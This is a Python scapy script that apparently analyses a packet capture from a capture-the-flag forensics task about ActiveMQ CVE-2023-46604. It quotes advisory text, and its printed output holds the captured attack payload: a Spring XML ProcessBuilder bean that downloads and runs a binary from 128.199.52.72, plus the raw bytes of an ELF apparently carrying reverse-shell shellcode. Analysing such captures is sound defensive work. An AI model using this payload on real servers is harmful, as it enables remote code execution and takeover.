from scapy.all import *
from collections import Counter

load_layer('http')

def force_http(pkt, *args, **kargs):
    if pkt.dport == 8000 or pkt.sport == 8000 or pkt.sport == 80 or pkt.dport == 80:
        return HTTP
    return TCP.guess_payload_class(pkt, *args, **kargs)

TCP.guess_payload_class = force_http

packets = sniff(offline="c119-OpenWire.pcap")

c = Counter()

for packet in packets:
    if packet.haslayer(IP):
        c[packet[IP].src] += 1
        if packet.haslayer(TCP):
            c[packet[IP].src + ":" + str(packet[TCP].dport)] += 1

c # Counter({'146.190.21.92': 2902, '146.190.21.92:43400': 2886, '134.209.197.3': 1976, '134.209.197.3:443': 1947, '134.209.197.3:8000': 13, '146.190.21.92:61616': 6, '84.239.49.16': 6, '84.239.49.16:443': 6, '134.209.197.3:47284': 5, '146.190.21.92:49750': 5, '146.190.21.92:49764': 5, '134.209.197.3:80': 5, '128.199.52.72': 5, '128.199.52.72:46158': 5, '134.209.197.3:49877': 3, '134.209.197.3:50230': 3})

'''
https://duckduckgo.com/?t=ffab&q=protocol+port+61616&ia=web

https://activemq.apache.org › components › artemis › documentation › latest › openwire.html
OpenWire - Apache ActiveMQ
Apache ActiveMQ Artemis supports the OpenWire protocol so that an Apache ActiveMQ "Classic" JMS client can talk directly to an Apache ActiveMQ Artemis server. By default there is an acceptor configured to accept OpenWire connections on port 61616.
https://www.openlogic.com › blog › activemq-cve-2023-46604
Addressing ActiveMQ CVE 2023-46604 | OpenLogic by Perforce
Jan 25, 2024How Does CVE 2023-46604 Work? The exploit process works in two stages. First, the attacker establishes a connection to ActiveMQ via the OpenWire protocol, usually running on port 61616. Then a carefully crafted OpenWire packet is sent to the system, where the attacker prompts 
'''

http_connection = defaultdict(bytearray)
open_http_connection = []
for packet in packets:
    if packet.haslayer(HTTP):
        if packet.haslayer(HTTPRequest):
            http_connection[(packet[IP].src, packet[IP].dst, packet[TCP].sport, packet[TCP].dport)].extend(packet[HTTPRequest].Path + b'\0')
        elif packet.haslayer(HTTPResponse) and packet.haslayer(Raw):
            http_connection[(packet[IP].dst, packet[IP].src, packet[TCP].dport, packet[TCP].sport)].extend(raw(packet[Raw]))
            print(http_connection[(packet[IP].dst, packet[IP].src, packet[TCP].dport, packet[TCP].sport)].split(b'\0', 1)[0].decode(), sha256(raw(packet[Raw])).hexdigest(), raw(packet[Raw]))
            del http_connection[(packet[IP].dst, packet[IP].src, packet[TCP].dport, packet[TCP].sport)]
        elif packet.haslayer(HTTPResponse):
            open_http_connection.append((packet[IP].dst, packet[IP].src, packet[TCP].dport, packet[TCP].sport))
        elif packet.haslayer(Raw) and (packet[IP].dst, packet[IP].src, packet[TCP].dport, packet[TCP].sport) in open_http_connection:
            open_http_connection.remove((packet[IP].dst, packet[IP].src, packet[TCP].dport, packet[TCP].sport))
            http_connection[(packet[IP].dst, packet[IP].src, packet[TCP].dport, packet[TCP].sport)].extend(raw(packet[Raw]))
            print(http_connection[(packet[IP].dst, packet[IP].src, packet[TCP].dport, packet[TCP].sport)].split(b'\0', 1)[0].decode(), sha256(raw(packet[Raw])).hexdigest(), raw(packet[Raw]))
            del http_connection[(packet[IP].dst, packet[IP].src, packet[TCP].dport, packet[TCP].sport)]

'''
/invoice.xml fd02aac47a23a4e40251b6ac9ba58574d506097a7f55c478efbf0b8f5eb3a96d b'<?xml version="1.0" encoding="UTF-8" ?>\n    <beans xmlns="http://www.springframework.org/schema/beans"\n       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"\n       xsi:schemaLocation="\n     http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">\n        <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">\n            <constructor-arg >\n            <list>\n                <!--value>open</value>\n                <value>-a</value>\n                <value>calculator</value -->\n                <value>bash</value>\n                <value>-c</value>\n                <value>curl -s -o /tmp/docker http://128.199.52.72/docker; chmod +x /tmp/docker; ./tmp/docker</value>\n            </list>\n            </constructor-arg>\n        </bean>\n    </beans>\n'
/invoice.xml fd02aac47a23a4e40251b6ac9ba58574d506097a7f55c478efbf0b8f5eb3a96d b'<?xml version="1.0" encoding="UTF-8" ?>\n    <beans xmlns="http://www.springframework.org/schema/beans"\n       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"\n       xsi:schemaLocation="\n     http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">\n        <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">\n            <constructor-arg >\n            <list>\n                <!--value>open</value>\n                <value>-a</value>\n                <value>calculator</value -->\n                <value>bash</value>\n                <value>-c</value>\n                <value>curl -s -o /tmp/docker http://128.199.52.72/docker; chmod +x /tmp/docker; ./tmp/docker</value>\n            </list>\n            </constructor-arg>\n        </bean>\n    </beans>\n'
/docker bb9af7d0d210754cbb6323cde3dbfbc38d666739472a9abd2d99d99dda50b84d b'\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00>\x00\x01\x00\x00\x00x\x00@\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00@\x008\x00\x01\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x07\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\xfa\x00\x00\x00\x00\x00\x00\x00|\x01\x00\x00\x00\x00\x00\x00\x00\x10\x00\x00\x00\x00\x00\x001\xffj\tX\x99\xb6\x10H\x89\xd6M1\xc9j"AZj\x07Z\x0f\x05H\x85\xc0xQj\nAYPj)X\x99j\x02_j\x01^\x0f\x05H\x85\xc0x;H\x97H\xb9\x02\x00\x01\xbb\x92\xbe\x15\\QH\x89\xe6j\x10Zj*X\x0f\x05YH\x85\xc0y%I\xff\xc9t\x18Wj#Xj\x00j\x05H\x89\xe7H1\xf6\x0f\x05YY_H\x85\xc0y\xc7j<Xj\x01_\x0f\x05^j~Z\x0f\x05H\x85\xc0x\xed\xff\xe6'
'''

'''
https://blog.sonicwall.com/en-us/2023/11/apache-activemq-remote-code-execution-cve_2023_46604/

Technical Overview
Apache ActiveMQ is a widely used open-source message broker written in Java, known for its multi-protocol compatibility. It offers clients the flexibility of choosing from a variety of programming languages and platforms, with support for JavaScript, C, C++, Python, .Net and others.

An attacker connected to OpenWire TCP port 61616 can send an OpenWire packet to unmarshall an ExceptionResponse object instance. By supplying an arbitrary class name as well as an arbitrary string parameter to the BaseDataStreamMarshaller.createThrowable, the attacker will, have access to an arbitrary class to be instantiated with a single command string parameter.
'''